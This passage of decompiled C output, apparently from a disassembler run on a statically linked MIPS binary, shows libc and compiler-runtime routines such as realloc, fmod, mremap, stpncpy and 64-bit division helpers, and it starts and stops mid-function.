    iVar1 = (*(code *)PTR___syscall_ret_000906dc)(0xfffff036);
    return iVar1;
  }
  *__pipedes = 0xfca;
  __pipedes[1] = in_v1;
  return 0;
}

// ---- set_size @ 0005b870 ----

void set_size(int param_1,int param_2,int param_3)

{
  int iVar1;
  
  iVar1 = (param_2 - param_1) - param_3;
  if ((param_2 - param_1 != param_3) && (*(undefined1 *)(param_2 - iVar1) = 0, 4 < iVar1)) {
    *(int *)(param_2 + -4) = iVar1;
    *(undefined1 *)(param_2 + -5) = 0;
    iVar1 = 5;
  }
  *(byte *)(param_1 + -3) = (*(byte *)(param_1 + -3) & 0x1f) + (char)iVar1 * ' ';
  return;
}

// ---- __libc_realloc @ 0005b8b4 ----

void * __libc_realloc(void *param_1,uint param_2)

{
  bool bVar1;
  undefined1 *in_zero;
  void *pvVar2;
  uint uVar3;
  int *piVar4;
  uint uVar5;
  uint uVar6;
  char *pcVar7;
  undefined1 *puVar8;
  uint uVar9;
  uint uVar10;
  int iVar11;
  uint uVar12;
  int iVar13;
  
  if (param_1 == (void *)0x0) {
    pvVar2 = (void *)__libc_malloc_impl(param_2);
    return pvVar2;
  }
  if (0x7fffeffe < param_2) goto LAB_0005b960;
  if (((uint)param_1 & 0xf) == 0) {
    uVar3 = (uint)*(ushort *)((int)param_1 + -2);
    uVar6 = *(byte *)((int)param_1 + -3) & 0x1f;
    if ((*(char *)((int)param_1 + -4) == '\0') ||
       ((uVar3 == 0 && (uVar3 = *(uint *)((int)param_1 + -8), 0xffff < (int)uVar3)))) {
      uVar12 = *(uint *)((int)param_1 + uVar3 * -0x10 + -0x10);
      pvVar2 = *(void **)(uVar12 + 8);
      if (((void *)((int)param_1 + uVar3 * -0x10 + -0x10) == pvVar2) &&
         ((((uVar9 = *(uint *)(uVar12 + 0x14), uVar6 <= uVar9 >> 0x1b &&
            ((*(uint *)(uVar12 + 0xc) >> uVar6 & 1) == 0)) &&
           ((*(uint *)(uVar12 + 0x10) >> uVar6 & 1) == 0)) &&
          ((*(int *)(uVar12 & 0xfffff000) == *(int *)PTR___malloc_context_000906f0 &&
           (((int *)(uVar12 & 0xfffff000))[1] == *(int *)(PTR___malloc_context_000906f0 + 4))))))) {
        uVar10 = uVar9 >> 0x14 & 0x3f;
        bVar1 = 0x2f < uVar10;
        if (bVar1) {
          if ((uVar9 & 0x3f00000) == 0x3f00000) goto LAB_0005ba98;
        }
        else {
          iVar13 = uVar6 * *(ushort *)(PTR___malloc_size_classes_000906f4 + uVar10 * 2);
          if ((iVar13 <= (int)uVar3) &&
             ((int)uVar3 <
              (int)((uint)*(ushort *)(PTR___malloc_size_classes_000906f4 + uVar10 * 2) + iVar13))) {
LAB_0005ba98:
            uVar5 = uVar9 & 0xfffff;
            if ((uVar5 == 0) || (uVar3 <= uVar5 * 0x100 - 1)) {
              if (((uVar9 & 0xf8000000) == 0) && (uVar5 != 0)) {
                iVar13 = uVar9 * 0x1000 + -0x10;
              }
              else {
                iVar13 = (uint)*(ushort *)(PTR___malloc_size_classes_000906f4 + uVar10 * 2) << 4;
              }
              iVar11 = (int)pvVar2 + uVar6 * iVar13 + 0x10;
              uVar3 = (uint)(*(byte *)((int)param_1 + -3) >> 5);
              pcVar7 = (char *)(iVar11 + iVar13 + -4);
              if ((uVar3 < 5) ||
                 (((uVar3 == 5 && (uVar3 = *(uint *)(pcVar7 + -4), 4 < uVar3)) &&
                  (pcVar7[-5] == '\0')))) {
                if (((uVar3 <= (uint)((int)pcVar7 - (int)param_1)) && (pcVar7[-uVar3] == '\0')) &&
                   (*pcVar7 == '\0')) {
                  if ((uint)((int)pcVar7 - (int)param_1) < param_2) {
                    if ((!bVar1) || (param_2 < 0x1ffec)) goto LAB_0005bd34;
                  }
                  else {
                    if (param_2 < 0x1ffec) {
                      uVar6 = param_2 + 3 >> 4;
                      uVar12 = uVar6 + 1;
                      if (0x9f < param_2 + 3) {
                        uVar9 = uVar12 >> 2 | uVar12 >> 1;
                        uVar9 = uVar9 | uVar9 >> 2;
                        uVar9 = uVar9 | uVar9 >> 4;
                        uVar9 = uVar9 | uVar9 >> 8;
                        uVar6 = ((char)PTR_DAT_0008ffd0
                                       [((uVar9 + 1 & ~uVar9) * 0x76be629 >> 0x1b) - 0x2090] + -1) *
                                4;
                        iVar13 = ((char)PTR_DAT_0008ffd0
                                        [((uVar9 + 1 & ~uVar9) * 0x76be629 >> 0x1b) - 0x2090] + -1)
                                 * 8;
                        if (*(ushort *)(PTR___malloc_size_classes_000906f4 + (uVar6 + 1) * 2) <
                            uVar12) {
                          uVar6 = uVar6 + 2;
                          iVar13 = uVar6 * 2;
                        }
                        if (*(ushort *)(PTR___malloc_size_classes_000906f4 + iVar13) < uVar12) {
                          uVar6 = uVar6 + 1;
                        }
                      }
                      if ((int)uVar10 <= (int)(uVar6 + 1)) {
                        set_size(param_1,pcVar7,param_2);
                        return param_1;
                      }
                      goto LAB_0005bd34;
                    }
                    if (!bVar1) goto LAB_0005bd34;
                  }
                  if ((uVar9 & 0x3f00000) == 0x3f00000) {
                    uVar10 = (int)param_1 + ((param_2 + 0x1013) - iVar11);
                    uVar6 = uVar10 & 0xfffff000;
                    if (uVar9 << 0xc != uVar6) {
                      pvVar2 = mremap(pvVar2,uVar9 << 0xc,uVar6,1);
                    }
                    if (pvVar2 != (void *)0xffffffff) {
                      *(void **)(uVar12 + 8) = pvVar2;
                      puVar8 = (undefined1 *)((int)pvVar2 + (uVar6 - 4));
                      param_1 = (void *)((int)param_1 + (int)pvVar2 + (0x10 - iVar11));
                      *(uint *)(uVar12 + 0x14) =
                           *(uint *)(uVar12 + 0x14) & 0xfff00000 | uVar10 >> 0xc;
                      *puVar8 = 0;
                      set_size(param_1,puVar8,param_2);
                      return param_1;
                    }
LAB_0005bd34:
                    pvVar2 = (void *)__libc_malloc_impl(param_2);
                    if (pvVar2 == (void *)0x0) {
                      return (void *)0x0;
                    }
                    uVar3 = (int)(pcVar7 + -uVar3) - (int)param_1;
                    if (param_2 < uVar3) {
                      uVar3 = param_2;
                    }
                    memcpy(pvVar2,param_1,uVar3);
                    __libc_free(param_1);
                    return pvVar2;
                  }
                }
              }
            }
          }
        }
      }
    }
  }
  *in_zero = 0;
  trap(0);
LAB_0005b960:
  piVar4 = __errno_location();
  *piVar4 = 0xc;
  return (void *)0x0;
}

// ---- copysign @ 0005bd94 ----

double copysign(double __x,double __y)

{
  return (double)CONCAT44((uint)((ulonglong)__x >> 0x20) & 0x7fffffff |
                          (uint)((ulonglong)__y >> 0x20) & 0x80000000,SUB84(__x,0));
}

// ---- fmod @ 0005bdc8 ----

double fmod(double __x,double __y)

{
  longlong lVar1;
  uint uVar2;
  uint uVar3;
  int iVar4;
  uint uVar5;
  ulonglong uVar6;
  ulonglong uVar7;
  DItype DVar8;
  uint local_res0;
  uint local_res8;
  int local_resc;
  undefined4 uVar9;
  undefined4 in_stack_ffffffdc;
  
  local_res8 = (uint)((ulonglong)__y >> 0x20);
  local_resc = SUB84(__y,0);
  lVar1 = (longlong)__y << 1;
  uVar2 = (uint)((ulonglong)lVar1 >> 0x20);
  uVar9 = 0x97e50;
  if (((lVar1 != 0) && ((local_res8 & 0x7fffffff) < 0x7ff00001)) &&
     (((local_res8 & 0x7fffffff) != 0x7ff00000 || (local_resc == 0)))) {
    local_res0 = (uint)((ulonglong)__x >> 0x20);
    uVar5 = local_res0 >> 0x14 & 0x7ff;
    if (uVar5 != 0x7ff) {
      uVar3 = (uint)((ulonglong)((longlong)__x << 1) >> 0x20);
      if ((uVar2 < uVar3) || ((uVar3 == uVar2 && ((uint)lVar1 < (uint)((longlong)__x << 1))))) {
        if (uVar5 == 0) {
          for (lVar1 = (longlong)__x << 0xc; -1 < lVar1; lVar1 = lVar1 << 1) {
            uVar5 = uVar5 - 1;
          }
          uVar6 = __ashldi3(CONCAT44(0x97e50,in_stack_ffffffdc),local_res0);
        }
        else {
          uVar6 = (ulonglong)__x & 0xfffffffffffff | 0x10000000000000;
        }
        uVar2 = local_res8 >> 0x14 & 0x7ff;
        if (uVar2 == 0) {
          for (lVar1 = (longlong)__y << 0xc; -1 < lVar1; lVar1 = lVar1 << 1) {
            uVar2 = uVar2 - 1;
          }
          uVar7 = __ashldi3(CONCAT44(uVar9,in_stack_ffffffdc),local_res8);
        }
        else {
          uVar7 = (ulonglong)__y & 0xfffffffffffff | 0x10000000000000;
        }
        while( true ) {
          uVar3 = (uint)uVar6 - (int)uVar7;
          iVar4 = ((int)(uVar6 >> 0x20) - (int)(uVar7 >> 0x20)) - (uint)((uint)uVar6 < uVar3);
          if ((int)uVar5 <= (int)uVar2) break;
          if ((-1 < iVar4) && (uVar6 = CONCAT44(iVar4,uVar3), iVar4 == 0 && uVar3 == 0))
          goto LAB_0005bf00;
          uVar6 = uVar6 << 1;
          uVar5 = uVar5 - 1;
        }
        if ((iVar4 < 0) || (uVar6 = CONCAT44(iVar4,uVar3), iVar4 != 0 || uVar3 != 0)) {
          while( true ) {
            uVar2 = (uint)(uVar6 >> 0x20);
            if (uVar2 >> 0x14 != 0) break;
            uVar5 = uVar5 - 1;
            uVar6 = uVar6 << 1;
          }
          if ((int)uVar5 < 1) {
            DVar8 = __lshrdi3(CONCAT44(uVar9,in_stack_ffffffdc),uVar2);
          }
          else {
            DVar8 = CONCAT44(uVar5 << 0x14 | uVar2 - 0x100000,(int)uVar6);
          }
          return (double)CONCAT44(local_res0 & 0x80000000 | (uint)((ulonglong)DVar8 >> 0x20),
                                  (int)DVar8);
        }
      }
      else if (lVar1 != (longlong)__x << 1) {
        return __x;
      }
LAB_0005bf00:
      return __x * 0.0;
    }
  }
  return (__x * __y) / (__x * __y);
}

// ---- mremap @ 0005c0bc ----

void * mremap(void *__addr,size_t __old_len,size_t __new_len,int __flags,...)

{
  int *piVar1;
  void *pvVar2;
  undefined4 uVar3;
  
  if (__new_len < 0x7fffffff) {
    if ((__flags & 2U) != 0) {
      __vm_wait();
    }
    syscall(0);
    uVar3 = 0x1047;
    if (__flags != 0) {
      uVar3 = 0xffffefb9;
    }
    pvVar2 = (void *)__syscall_ret(uVar3,__old_len,__new_len);
  }
  else {
    piVar1 = __errno_location();
    *piVar1 = 0xc;
    pvVar2 = (void *)0xffffffff;
  }
  return pvVar2;
}

// ---- stpncpy @ 0005c1a0 ----

char * stpncpy(char *__dest,char *__src,size_t __n)

{
  char cVar1;
  uint uVar2;
  uint uVar3;
  
  uVar2 = (uint)__src & 3;
  uVar3 = __n;
  if ((((uint)__src ^ (uint)__dest) & 3) == 0) {
    while (__n = uVar3, uVar2 != 0) {
      if (uVar3 == 0) goto LAB_0005c260;
      cVar1 = *__src;
      __src = (char *)((int)__src + 1);
      uVar2 = (uint)__src & 3;
      *__dest = cVar1;
      if (cVar1 == '\0') goto LAB_0005c260;
      __dest = (char *)((int)__dest + 1);
      uVar3 = uVar3 - 1;
    }
    if ((uVar3 == 0) || (*__src == '\0')) goto LAB_0005c260;
    if (3 < uVar3) {
      do {
        uVar2 = *(uint *)__src;
        __n = uVar3 - 4;
        if ((uVar2 + 0xfefefeff & ~uVar2 & 0x80808080) != 0) goto LAB_0005c250;
        *(uint *)__dest = uVar2;
        __src = (char *)((int)__src + 4);
        __dest = (char *)((int)__dest + 4);
        uVar3 = __n;
      } while (3 < __n);
      goto LAB_0005c2b4;
    }
  }
  else {
LAB_0005c2b4:
    uVar3 = __n;
    if (__n == 0) goto LAB_0005c260;
  }
LAB_0005c250:
  do {
    cVar1 = *__src;
    __src = (char *)((int)__src + 1);
    *__dest = cVar1;
    __n = uVar3;
    if (cVar1 == '\0') break;
    __n = uVar3 - 1;
    __dest = (char *)((int)__dest + 1);
    uVar3 = __n;
  } while (__n != 0);
LAB_0005c260:
  memset(__dest,0,__n);
  return (char *)(uint *)__dest;
}

// ---- __ashldi3 @ 0005c2d0 ----

DItype __ashldi3(DItype u,shift_count_type b)

{
  uint in_a1;
  uint in_a2;
  
  if (in_a2 == 0) {
    return CONCAT44(b,in_a1);
  }
  if (0 < (int)(0x20 - in_a2)) {
    return CONCAT44(b << (in_a2 & 0x1f) | in_a1 >> (0x20 - in_a2 & 0x1f),in_a1 << (in_a2 & 0x1f));
  }
  return (ulonglong)(in_a1 << (in_a2 & 0x1f)) << 0x20;
}

// ---- __divdi3 @ 0005c320 ----

DItype __divdi3(DItype u,DItype v)

{
  longlong lVar1;
  uint uVar2;
  uint uVar3;
  uint in_a0;
  uint in_a1;
  uint in_a2;
  uint uVar4;
  uint in_a3;
  uint uVar5;
  int iVar6;
  uint uVar7;
  uint uVar8;
  uint uVar9;
  uint uVar10;
  uint uVar11;
  
  if ((int)in_a0 < 0) {
    in_a0 = -(uint)(in_a1 != 0) - in_a0;
    in_a1 = -in_a1;
    uVar3 = 0xffffffff;
  }
  else {
    uVar3 = 0;
  }
  if ((int)in_a2 < 0) {
    uVar3 = ~uVar3;
    in_a2 = -(uint)(in_a3 != 0) - in_a2;
    in_a3 = -in_a3;
  }
  if (in_a2 != 0) {
    if (in_a0 < in_a2) {
      uVar4 = 0;
      uVar7 = 0;
    }
    else {
      if (in_a2 < 0x10000) {
        iVar6 = (in_a2 < 0x100 ^ 1) * 8;
        uVar4 = (uint)(byte)PTR___clz_tab_00090690[in_a2 >> iVar6] + iVar6;
      }
      else {
        iVar6 = 0x10;
        if (0xffffff < in_a2) {
          iVar6 = 0x18;
        }
        uVar4 = (uint)(byte)PTR___clz_tab_00090690[in_a2 >> iVar6] + iVar6;
      }
      if (uVar4 == 0x20) {
        if (in_a2 < in_a0) {
          uVar4 = 1;
          uVar7 = 0;
        }
        else {
          uVar4 = in_a1 < in_a3 ^ 1;
          uVar7 = 0;
        }
      }
      else {
        uVar2 = 0x20 - uVar4;
        uVar8 = in_a3 >> (uVar4 & 0x1f) | in_a2 << (uVar2 & 0x1f);
        uVar7 = in_a0 >> (uVar4 & 0x1f);
        uVar9 = uVar8 >> 0x10;
        uVar10 = uVar7 / uVar9;
        if (uVar9 == 0) {
          trap(0x1c00);
        }
        uVar5 = in_a1 >> (uVar4 & 0x1f) | in_a0 << (uVar2 & 0x1f);
        uVar4 = uVar7 % uVar9 << 0x10 | uVar5 >> 0x10;
        uVar11 = (uVar8 & 0xffff) * uVar10;
        uVar7 = uVar10;
        if (uVar4 < uVar11) {
          uVar4 = uVar4 + uVar8;
          uVar7 = uVar10 - 1;
          if ((uVar8 <= uVar4) && (uVar4 < uVar11)) {
            uVar7 = uVar10 - 2;
            uVar4 = uVar4 + uVar8;
          }
        }
        uVar10 = (uVar4 - uVar11) / uVar9;
        if (uVar9 == 0) {
          trap(0x1c00);
        }
        uVar9 = (uVar4 - uVar11) % uVar9 << 0x10 | uVar5 & 0xffff;
        uVar5 = (uVar8 & 0xffff) * uVar10;
        uVar4 = uVar10;
        if (uVar9 < uVar5) {
          uVar9 = uVar9 + uVar8;
          uVar4 = uVar10 - 1;
          if ((uVar8 <= uVar9) && (uVar9 < uVar5)) {
            uVar4 = uVar10 - 2;
            uVar9 = uVar9 + uVar8;
          }
        }
        uVar4 = uVar7 << 0x10 | uVar4;
        lVar1 = (ulonglong)uVar4 * (ulonglong)(in_a3 << (uVar2 & 0x1f));
        uVar7 = (uint)((ulonglong)lVar1 >> 0x20);
        if ((uVar9 - uVar5 < uVar7) ||
           ((uVar9 - uVar5 == uVar7 && (in_a1 << (uVar2 & 0x1f) < (uint)lVar1)))) {
          uVar4 = uVar4 - 1;
          uVar7 = 0;
        }
        else {
          uVar7 = 0;
        }
      }
    }
    goto LAB_0005c49c;
  }
  if (in_a0 < in_a3) {
    if (in_a3 < 0x10000) {
      iVar6 = (in_a3 < 0x100 ^ 1) << 3;
    }
    else if (in_a3 < 0x1000000) {
      iVar6 = 0x10;
    }
    else {
      iVar6 = 0x18;
    }
    uVar4 = (uint)(byte)PTR___clz_tab_00090690[in_a3 >> iVar6] + iVar6;
    uVar7 = 0x20 - uVar4;
    if (uVar4 != 0x20) {
      in_a3 = in_a3 << (uVar7 & 0x1f);
      in_a0 = in_a1 >> (uVar4 & 0x1f) | in_a0 << (uVar7 & 0x1f);
      in_a1 = in_a1 << (uVar7 & 0x1f);
    }
    uVar4 = in_a3 >> 0x10;
    uVar7 = in_a0 / uVar4;
    if (uVar4 == 0) {
      trap(0x1c00);
    }
    uVar2 = in_a0 % uVar4 << 0x10 | in_a1 >> 0x10;
    uVar9 = (in_a3 & 0xffff) * uVar7;
    uVar8 = uVar7;
    if (uVar2 < uVar9) {
      uVar2 = uVar2 + in_a3;
      uVar8 = uVar7 - 1;
      if ((in_a3 <= uVar2) && (uVar2 < uVar9)) {
        uVar2 = uVar2 + in_a3;
        uVar8 = uVar7 - 2;
      }
    }
    uVar7 = (uVar2 - uVar9) / uVar4;
    if (uVar4 == 0) {
      trap(0x1c00);
    }
    uVar2 = (uVar2 - uVar9) % uVar4 << 0x10 | in_a1 & 0xffff;
    uVar9 = (in_a3 & 0xffff) * uVar7;
    uVar4 = uVar7;
    if (uVar2 < uVar9) {
      uVar2 = in_a3 + uVar2;
      uVar4 = uVar7 - 1;
      if ((in_a3 <= uVar2) && (uVar2 < uVar9)) {
        uVar4 = uVar7 - 2;
      }
    }
    uVar4 = uVar8 << 0x10 | uVar4;
    uVar7 = 0;
    goto LAB_0005c49c;
  }
  if (in_a3 == 0) {
    in_a3 = 1 / 0;
    trap(0x1c00);
  }
  if (in_a3 < 0x10000) {
    iVar6 = (in_a3 < 0x100 ^ 1) * 8;
    uVar4 = (uint)(byte)PTR___clz_tab_00090690[in_a3 >> iVar6] + iVar6;
    if (uVar4 != 0x20) goto LAB_0005c680;
LAB_0005c57c:
    uVar2 = in_a0 - in_a3;
    uVar8 = in_a3 >> 0x10;
    uVar5 = in_a3 & 0xffff;
    uVar7 = 1;
  }
  else {
    iVar6 = 0x10;
    if (0xffffff < in_a3) {
      iVar6 = 0x18;
    }
    uVar4 = (uint)(byte)PTR___clz_tab_00090690[in_a3 >> iVar6] + iVar6;
    if (uVar4 == 0x20) goto LAB_0005c57c;
LAB_0005c680:
    uVar2 = 0x20 - uVar4;
    in_a3 = in_a3 << (uVar2 & 0x1f);
    uVar7 = in_a0 >> (uVar4 & 0x1f);
    uVar8 = in_a3 >> 0x10;
    uVar9 = uVar7 / uVar8;
    if (uVar8 == 0) {
      trap(0x1c00);
    }
    uVar5 = in_a3 & 0xffff;
    uVar10 = in_a1 >> (uVar4 & 0x1f) | in_a0 << (uVar2 & 0x1f);
    in_a1 = in_a1 << (uVar2 & 0x1f);
    uVar7 = uVar7 % uVar8 << 0x10 | uVar10 >> 0x10;
    uVar2 = uVar5 * uVar9;
    uVar4 = uVar9;
    if (uVar7 < uVar2) {
      uVar7 = uVar7 + in_a3;
      uVar4 = uVar9 - 1;
      if ((in_a3 <= uVar7) && (uVar7 < uVar2)) {
        uVar4 = uVar9 - 2;
        uVar7 = uVar7 + in_a3;
      }
    }
    uVar9 = (uVar7 - uVar2) / uVar8;
    if (uVar8 == 0) {
      trap(0x1c00);
    }
    uVar2 = (uVar7 - uVar2) % uVar8 << 0x10 | uVar10 & 0xffff;
    uVar10 = uVar5 * uVar9;
    uVar7 = uVar9;
    if (uVar2 < uVar10) {
      uVar2 = uVar2 + in_a3;
      uVar7 = uVar9 - 1;
      if ((in_a3 <= uVar2) && (uVar2 < uVar10)) {
        uVar7 = uVar9 - 2;
        uVar2 = uVar2 + in_a3;
      }
    }
    uVar2 = uVar2 - uVar10;
    uVar7 = uVar4 << 0x10 | uVar7;
  }
  uVar4 = uVar2 / uVar8;
  if (uVar8 == 0) {
    trap(0x1c00);
  }
  uVar9 = uVar2 % uVar8 << 0x10 | in_a1 >> 0x10;
  uVar10 = uVar4 * uVar5;
  uVar2 = uVar4;
  if (uVar9 < uVar10) {
    uVar9 = uVar9 + in_a3;
    uVar2 = uVar4 - 1;
    if ((in_a3 <= uVar9) && (uVar9 < uVar10)) {
      uVar9 = uVar9 + in_a3;
      uVar2 = uVar4 - 2;
    }
  }
  uVar4 = (uVar9 - uVar10) / uVar8;
  if (uVar8 == 0) {
    trap(0x1c00);
  }
  uVar8 = (uVar9 - uVar10) % uVar8 << 0x10 | in_a1 & 0xffff;
  if (uVar8 < uVar4 * uVar5) {
    uVar8 = in_a3 + uVar8;
    if ((uVar8 < in_a3) || (uVar4 * uVar5 <= uVar8)) {
      uVar4 = uVar2 << 0x10 | uVar4 - 1;
      goto LAB_0005c49c;
    }
    uVar4 = uVar4 - 2;
  }
  uVar4 = uVar2 << 0x10 | uVar4;
LAB_0005c49c:
  if (uVar3 != 0) {
    uVar7 = -(uint)(uVar4 != 0) - uVar7;
    uVar4 = -uVar4;
  }
  return CONCAT44(uVar7,uVar4);
}

// ---- __udivdi3 @ 0005c930 ----

UDItype __udivdi3(UDItype n,UDItype d)

{
  longlong lVar1;
  uint uVar2;
  uint uVar3;
  uint in_a0;
  uint in_a1;
  USItype d1;
  uint in_a2;
  int iVar4;
  uint uVar5;
  USItype d0;
  uint in_a3;
  uint uVar6;
  uint uVar7;
  uint uVar8;
  uint uVar9;
  uint uVar10;
  
  if (in_a2 != 0) {
    if (in_a0 < in_a2) {
      uVar3 = 0;
    }
    else {
      if (in_a2 < 0x10000) {
        iVar4 = (in_a2 < 0x100 ^ 1) * 8;
        uVar3 = (uint)(byte)PTR___clz_tab_00090690[in_a2 >> iVar4] + iVar4;
      }
      else {
        iVar4 = 0x10;
        if (0xffffff < in_a2) {
          iVar4 = 0x18;
        }
        uVar3 = (uint)(byte)PTR___clz_tab_00090690[in_a2 >> iVar4] + iVar4;
      }
      if (uVar3 == 0x20) {
        if (in_a2 < in_a0) {
          uVar3 = 1;
        }
        else {
          uVar3 = in_a1 < in_a3 ^ 1;
        }
      }
      else {
        uVar2 = 0x20 - uVar3;
        uVar7 = in_a3 >> (uVar3 & 0x1f) | in_a2 << (uVar2 & 0x1f);
        uVar8 = uVar7 >> 0x10;
        uVar5 = in_a0 >> (uVar3 & 0x1f);
        uVar9 = uVar5 / uVar8;
        if (uVar8 == 0) {
          trap(0x1c00);
        }
        uVar6 = in_a1 >> (uVar3 & 0x1f) | in_a0 << (uVar2 & 0x1f);
        uVar3 = uVar5 % uVar8 << 0x10 | uVar6 >> 0x10;
        uVar10 = (uVar7 & 0xffff) * uVar9;
        uVar5 = uVar9;
        if (uVar3 < uVar10) {
          uVar3 = uVar3 + uVar7;
          uVar5 = uVar9 - 1;
          if ((uVar7 <= uVar3) && (uVar3 < uVar10)) {
            uVar5 = uVar9 - 2;
            uVar3 = uVar3 + uVar7;
          }
        }
        uVar9 = (uVar3 - uVar10) / uVar8;
        if (uVar8 == 0) {
          trap(0x1c00);
        }
        uVar8 = (uVar3 - uVar10) % uVar8 << 0x10 | uVar6 & 0xffff;
        uVar6 = (uVar7 & 0xffff) * uVar9;
        uVar3 = uVar9;
        if (uVar8 < uVar6) {
          uVar8 = uVar8 + uVar7;
          uVar3 = uVar9 - 1;
          if ((uVar7 <= uVar8) && (uVar8 < uVar6)) {
            uVar3 = uVar9 - 2;
            uVar8 = uVar8 + uVar7;
          }
        }
        uVar3 = uVar5 << 0x10 | uVar3;
        lVar1 = (ulonglong)uVar3 * (ulonglong)(in_a3 << (uVar2 & 0x1f));
        uVar5 = (uint)((ulonglong)lVar1 >> 0x20);
        if ((uVar8 - uVar6 < uVar5) ||
           ((uVar8 - uVar6 == uVar5 && (in_a1 << (uVar2 & 0x1f) < (uint)lVar1)))) {
          uVar3 = uVar3 - 1;
        }
      }
    }
    return (UDItype)uVar3;
  }
  if (in_a0 < in_a3) {
    if (in_a3 < 0x10000) {
      iVar4 = (in_a3 < 0x100 ^ 1) << 3;
    }
    else if (in_a3 < 0x1000000) {
      iVar4 = 0x10;
    }
    else {
      iVar4 = 0x18;
    }
    uVar3 = (uint)(byte)PTR___clz_tab_00090690[in_a3 >> iVar4] + iVar4;
    uVar5 = 0x20 - uVar3;
    if (uVar3 != 0x20) {
      in_a3 = in_a3 << (uVar5 & 0x1f);
      in_a0 = in_a1 >> (uVar3 & 0x1f) | in_a0 << (uVar5 & 0x1f);
      in_a1 = in_a1 << (uVar5 & 0x1f);
    }
    uVar3 = in_a3 >> 0x10;
    uVar5 = in_a0 / uVar3;
    if (uVar3 == 0) {
      trap(0x1c00);
    }
    uVar2 = in_a0 % uVar3 << 0x10 | in_a1 >> 0x10;
    uVar8 = (in_a3 & 0xffff) * uVar5;
    uVar7 = uVar5;
    if (uVar2 < uVar8) {
      uVar2 = uVar2 + in_a3;
      uVar7 = uVar5 - 1;
      if ((in_a3 <= uVar2) && (uVar2 < uVar8)) {
        uVar2 = uVar2 + in_a3;
        uVar7 = uVar5 - 2;
      }
    }
    uVar5 = (uVar2 - uVar8) / uVar3;
    if (uVar3 == 0) {
      trap(0x1c00);
    }
    uVar2 = (uVar2 - uVar8) % uVar3 << 0x10 | in_a1 & 0xffff;
    uVar8 = (in_a3 & 0xffff) * uVar5;
    uVar3 = uVar5;
    if (uVar2 < uVar8) {
      uVar2 = in_a3 + uVar2;
      uVar3 = uVar5 - 1;
      if ((in_a3 <= uVar2) && (uVar2 < uVar8)) {
        uVar3 = uVar5 - 2;
      }
    }
    return (UDItype)(uVar7 << 0x10 | uVar3);
  }
  if (in_a3 == 0) {
    in_a3 = 1 / 0;
    trap(0x1c00);
  }
  if (in_a3 < 0x10000) {
    iVar4 = (in_a3 < 0x100 ^ 1) * 8;
    uVar3 = (uint)(byte)PTR___clz_tab_00090690[in_a3 >> iVar4] + iVar4;
    if (uVar3 != 0x20) goto LAB_0005cc40;
LAB_0005cb4c:
    uVar2 = in_a0 - in_a3;
    uVar7 = in_a3 >> 0x10;
    uVar6 = in_a3 & 0xffff;
    uVar5 = 1;
  }
  else {
    iVar4 = 0x10;
    if (0xffffff < in_a3) {
      iVar4 = 0x18;
    }
    uVar3 = (uint)(byte)PTR___clz_tab_00090690[in_a3 >> iVar4] + iVar4;
    if (uVar3 == 0x20) goto LAB_0005cb4c;
LAB_0005cc40:
    uVar2 = 0x20 - uVar3;
    in_a3 = in_a3 << (uVar2 & 0x1f);
    uVar5 = in_a0 >> (uVar3 & 0x1f);
    uVar7 = in_a3 >> 0x10;
    uVar8 = uVar5 / uVar7;
    if (uVar7 == 0) {
      trap(0x1c00);
    }
    uVar6 = in_a3 & 0xffff;
    uVar9 = in_a1 >> (uVar3 & 0x1f) | in_a0 << (uVar2 & 0x1f);
    in_a1 = in_a1 << (uVar2 & 0x1f);
    uVar5 = uVar5 % uVar7 << 0x10 | uVar9 >> 0x10;
    uVar2 = uVar6 * uVar8;
    uVar3 = uVar8;
    if (uVar5 < uVar2) {
      uVar5 = uVar5 + in_a3;
      uVar3 = uVar8 - 1;
      if ((in_a3 <= uVar5) && (uVar5 < uVar2)) {
        uVar3 = uVar8 - 2;
        uVar5 = uVar5 + in_a3;
      }
    }
    uVar8 = (uVar5 - uVar2) / uVar7;
    if (uVar7 == 0) {
      trap(0x1c00);
    }
    uVar2 = (uVar5 - uVar2) % uVar7 << 0x10 | uVar9 & 0xffff;
    uVar9 = uVar6 * uVar8;
    uVar5 = uVar8;
    if (uVar2 < uVar9) {
      uVar2 = uVar2 + in_a3;
      uVar5 = uVar8 - 1;
      if ((in_a3 <= uVar2) && (uVar2 < uVar9)) {
        uVar5 = uVar8 - 2;
        uVar2 = uVar2 + in_a3;
      }
    }
    uVar2 = uVar2 - uVar9;
    uVar5 = uVar3 << 0x10 | uVar5;
  }
  uVar3 = uVar2 / uVar7;
  if (uVar7 == 0) {
    trap(0x1c00);
  }
  uVar8 = uVar2 % uVar7 << 0x10 | in_a1 >> 0x10;
  uVar9 = uVar3 * uVar6;
  uVar2 = uVar3;
  if (uVar8 < uVar9) {
    uVar8 = uVar8 + in_a3;
    uVar2 = uVar3 - 1;
    if ((in_a3 <= uVar8) && (uVar8 < uVar9)) {
      uVar8 = uVar8 + in_a3;
      uVar2 = uVar3 - 2;
    }
  }
  uVar3 = (uVar8 - uVar9) / uVar7;
  if (uVar7 == 0) {
    trap(0x1c00);
  }
  uVar7 = (uVar8 - uVar9) % uVar7 << 0x10 | in_a1 & 0xffff;
  uVar8 = in_a3 + uVar7;
  if (uVar7 < uVar3 * uVar6) {
    if ((uVar8 < in_a3) || (uVar3 * uVar6 <= uVar8)) {
      uVar3 = uVar2 << 0x10 | uVar3 - 1;
      goto LAB_0005cc0c;
    }
    uVar3 = uVar3 - 2;
  }
  uVar3 = uVar2 << 0x10 | uVar3;
LAB_0005cc0c:
  return CONCAT44(uVar5,uVar3);
}

// ---- __umoddi3 @ 0005cef0 ----

UDItype __umoddi3(UDItype u,UDItype v)

{
  longlong lVar1;
  uint uVar2;
  uint uVar3;
  uint uVar4;
  uint in_a0;
  uint uVar5;
  uint in_a1;
  USItype d1;
  uint in_a2;
  int iVar6;
  uint uVar7;
  USItype d0;
  uint in_a3;
  uint uVar8;
  uint uVar9;
  uint uVar10;
  uint uVar11;
  uint uVar12;
  uint uVar13;
  
  if (in_a2 != 0) {
    if (in_a0 < in_a2) {
      return CONCAT44(in_a0,in_a1);
    }
    if (in_a2 < 0x10000) {
      iVar6 = (in_a2 < 0x100 ^ 1) * 8;
      uVar4 = (uint)(byte)PTR___clz_tab_00090690[in_a2 >> iVar6] + iVar6;
    }
    else {
      iVar6 = 0x10;
      if (0xffffff < in_a2) {
        iVar6 = 0x18;
      }
      uVar4 = (uint)(byte)PTR___clz_tab_00090690[in_a2 >> iVar6] + iVar6;
    }
    if (uVar4 != 0x20) {
      uVar11 = 0x20 - uVar4;
      uVar2 = in_a3 >> (uVar4 & 0x1f) | in_a2 << (uVar11 & 0x1f);
      uVar10 = uVar2 >> 0x10;
